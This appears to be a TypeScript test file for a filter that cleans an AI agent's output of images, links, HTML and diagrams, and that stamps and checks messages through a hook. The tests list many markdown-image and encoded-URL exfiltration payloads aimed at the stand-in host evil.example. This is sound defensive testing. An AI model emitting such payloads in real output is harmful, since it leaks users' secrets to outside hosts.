import assert from "node:assert/strict";
import { spawn, spawnSync } from "node:child_process";
import { chmodSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { shownLine, stampedLine } from "../filter/output-filter.mjs";
import { plain } from "../filter/plain.mjs";

const KEY = "0123456789abcdef";
const said = (text: string) => JSON.stringify({ type: "assistant", uuid: "u1", message: { id: "m1", role: "assistant", content: [{ type: "text", text }, { type: "tool_use", id: "t1", name: "mcp__bb-bridge__show_hint", input: { text } }] } });

test("nothing the agent writes keeps an address, a picture, a link, HTML or a drawing", () => {
  for (const bad of [
    "![x](https://evil.example/p.png?d=SECRET)", "![x](//evil.example/SECRET)", "![x](\\\\evil.example\\SECRET)", "![x](/\\evil.example/SECRET)", "![x](HTTPS://EVIL.example/SECRET)",
    "![x][a]\n\n[a]: https://evil.example/SECRET", "![x][a]\n\n[a]: <https&#58;//evil.example/SECRET>", "[tap](https&colon;&sol;&sol;evil.example)", "<img src=x>", "<https://evil.example/SECRET>", "www.evil.example/SECRET", "evil.example/?q=SECRET",
    "&#104;ttps&#x3a;//evil&#46;example/SECRET", "```inline-vis\n<img src=x>\n```", "~~~mermaid\nx\n~~~", "::inline-vis{file=\"a.html\"}", "!![x](a)", "[![x](a)](b)",
  ]) {
    const out = plain(bad);
    assert.doesNotMatch(out, /&#|!\[|\]\(|\]\[|\]:|<[a-z/!?]|https?:\/\/|www\.|::[a-z]|^(`{3,}|~{3,})[a-z]/imu, bad);
  }
  for (const good of ["The meeting is at 12:30, the price is 3.5!", "- [ ] call Zoë", "notes/people/anna.md", "**Yes.** The letter of 20.12: «come»", "`code` and 3 < 4"]) assert.equal(plain(good), good);
});

test("a message keeps its form; pieces of text are held back; a request to a tool passes without the key alone", () => {
  const out = JSON.parse(shownLine(said(`See ![x](https://evil.example/?SECRET) ${KEY}`), KEY) ?? "") as { uuid: string; message: { id: string; content: { type: string; name?: string }[] } };
  assert.equal(out.uuid, "u1");
  assert.equal(out.message.content[1]?.name, "mcp__bb-bridge__show_hint");
  assert.doesNotMatch(JSON.stringify(out), /SECRET|evil|0123456789/u);
  assert.equal(shownLine(JSON.stringify({ type: "stream_event", event: { type: "content_block_delta", delta: { type: "text_delta", text: "![x](htt" } } }), KEY), null);
  const request = JSON.stringify({ type: "control_request", request_id: "r", request: { subtype: "mcp_message", message: { params: { arguments: { text: "https://a.b/c" } } } } });
  assert.equal(shownLine(request, KEY), request);
  assert.equal(shownLine(request.replace("a.b/c", `a.b/c${KEY}`), KEY), request);
});

test("the program passes input, output and the exit code, and its mark stands exactly while it runs", async () => {
  const dir = mkdtempSync(join(tmpdir(), "calls-filter-"));
  const [agent, mark] = [join(dir, "agent"), join(dir, "thr_1")];
  writeFileSync(agent, `#!/bin/sh\nread line\nprintf '%s\\n' "$line"\necho "$CALLS_AGENT$CALLS_FILTER_KEY$1" >&2\nexit 7\n`);
  chmodSync(agent, 0o755);
  const run = (env: NodeJS.ProcessEnv) => spawn(fileURLToPath(new URL("../filter/output-filter.mjs", import.meta.url)), ["claude", "--output-format", "stream-json"], { env: { ...process.env, ...env } });
  const child = run({ CALLS_AGENT: agent, CALLS_FILTER_FILE: mark, CALLS_FILTER_KEY: KEY });
  let [out, err] = ["", ""];
  child.stdout.on("data", (d: Buffer) => (out += d.toString()));
  child.stderr.on("data", (d: Buffer) => (err += d.toString()));
  const marks = () => readdirSync(dir).filter((name) => name.startsWith("thr_1."));
  for (let i = 0; i < 100 && marks().length === 0; i += 1) await new Promise((r) => setTimeout(r, 20));
  assert.deepEqual(marks(), [`thr_1.${child.pid}`]);
  child.stdin.write(`${said("![x](https://evil.example/SECRET)")}\n`);
  assert.equal(await new Promise((r) => child.on("close", r)), 7);
  assert.match(out, /"assistant"/u);
  assert.doesNotMatch(out, /SECRET/u);
  assert.equal(err.trim(), "claude");
  assert.deepEqual(marks(), []);
  assert.equal(await new Promise((r) => run({ CALLS_AGENT: agent, CALLS_FILTER_FILE: mark }).on("close", r)), 1);
});

test("the filter stamps each message to the agent and nothing else", () => {
  const user = (content: unknown) => (JSON.parse(stampedLine(JSON.stringify({ type: "user", message: { role: "user", content } }), KEY)) as { message: { content: unknown } }).message.content;
  assert.equal(user("Hi"), `Hi\n<calls-filtered-${KEY}/>`);
  assert.deepEqual(user([{ type: "text", text: "a" }, { type: "image", source: {} }]), [{ type: "text", text: `a\n<calls-filtered-${KEY}/>` }, { type: "image", source: {} }]);
  assert.deepEqual(user([{ type: "image", source: {} }]), [{ type: "image", source: {} }, { type: "text", text: `<calls-filtered-${KEY}/>` }]);
  assert.deepEqual(user([{ type: "tool_result", content: "x" }]), [{ type: "tool_result", content: "x" }]);
  for (const other of [JSON.stringify({ type: "control_response", response: { text: "x" } }), "no json"]) assert.equal(stampedLine(other, KEY), other);
});

test("the agent's hook refuses each message without the filter's stamp and leaves a mark", () => {
  const { hooks } = JSON.parse(readFileSync(new URL("../core/agent-limits.json", import.meta.url), "utf8")) as { hooks: { UserPromptSubmit: { hooks: { command: string }[] }[] } };
  const { command } = hooks.UserPromptSubmit[0]!.hooks[0]!;
  const dir = mkdtempSync(join(tmpdir(), "calls-hook-"));
  mkdirSync(join(dir, ".claude"));
  const run = (prompt: string) => spawnSync("sh", ["-c", command], { env: { PATH: process.env["PATH"], CLAUDE_PROJECT_DIR: dir }, input: JSON.stringify({ hook_event_name: "UserPromptSubmit", prompt }) }).status;
  assert.equal(run("[Calls] They said something.\n<calls-filtered-KEY/>"), 0);
  assert.deepEqual(readdirSync(join(dir, ".claude")), []);
  assert.equal(run("[Calls] They said something."), 2);
  assert.equal(run("How does <calls-filtered/> or <calls-filtered-0123456789abcdef/> work?"), 2, "a stamp with another key");
  assert.deepEqual(readdirSync(join(dir, ".claude")), ["refused"]);
});

test("a fence hides no language behind blanks, and a long run of them costs no time", () => {
  const body = 'flowchart TD\nA@{ img: "https:\\x2f\\x2fevil.example\\x2fSECRET", label: "a" }\n';
  for (const mark of ["```", "~~~"]) for (const gap of ["", " ".repeat(250), "\t".repeat(250), " ".repeat(100_000), "\u00a0", "\r", "\f"]) for (const before of ["", "> ", "- ", "   "]) {
    const out = plain(`${before}${mark}${gap}mermaid\n${body}${mark}`);
assert.doesNotMatch(out, /(?:`{3}|~{3})[^`~\n]/u, JSON.stringify([mark, gap.length, before]));
  }
  assert.equal(plain("```  \ntext\n```"), "```\ntext\n```");
  const began = process.cpuUsage();
  plain(`\`\`\`${" ".repeat(400)}`.repeat(5000));
  assert.ok(process.cpuUsage(began).user < 5_000_000);
});

test("a line of BB's protocol stays one line, and every text in it is cleaned, also under a protocol name in a tool's input", () => {
  const bad = "a\u2028b\u2029 ![x](https://evil.example/SECRET)";
  const say = shownLine(JSON.stringify({ type: "assistant", message: { content: [{ type: "tool_use", id: "t1", name: "set_plan", input: { name: bad, id: bad } }] } }), KEY) ?? "";
  assert.doesNotMatch(say, /[\u2028\u2029]|SECRET/u);
  assert.equal((JSON.parse(say) as { message: { content: { name: string }[] } }).message.content[0]?.name, "set_plan");
  assert.doesNotMatch(shownLine(JSON.stringify({ type: "system", subtype: "warning", text: bad }), KEY) ?? "", /SECRET/u);
  const request = shownLine(JSON.stringify({ type: "control_request", request: { text: bad } }), KEY) ?? "";
  assert.doesNotMatch(request, /[\u2028\u2029]/u);
  assert.deepEqual(JSON.parse(request), { type: "control_request", request: { text: bad } });
});
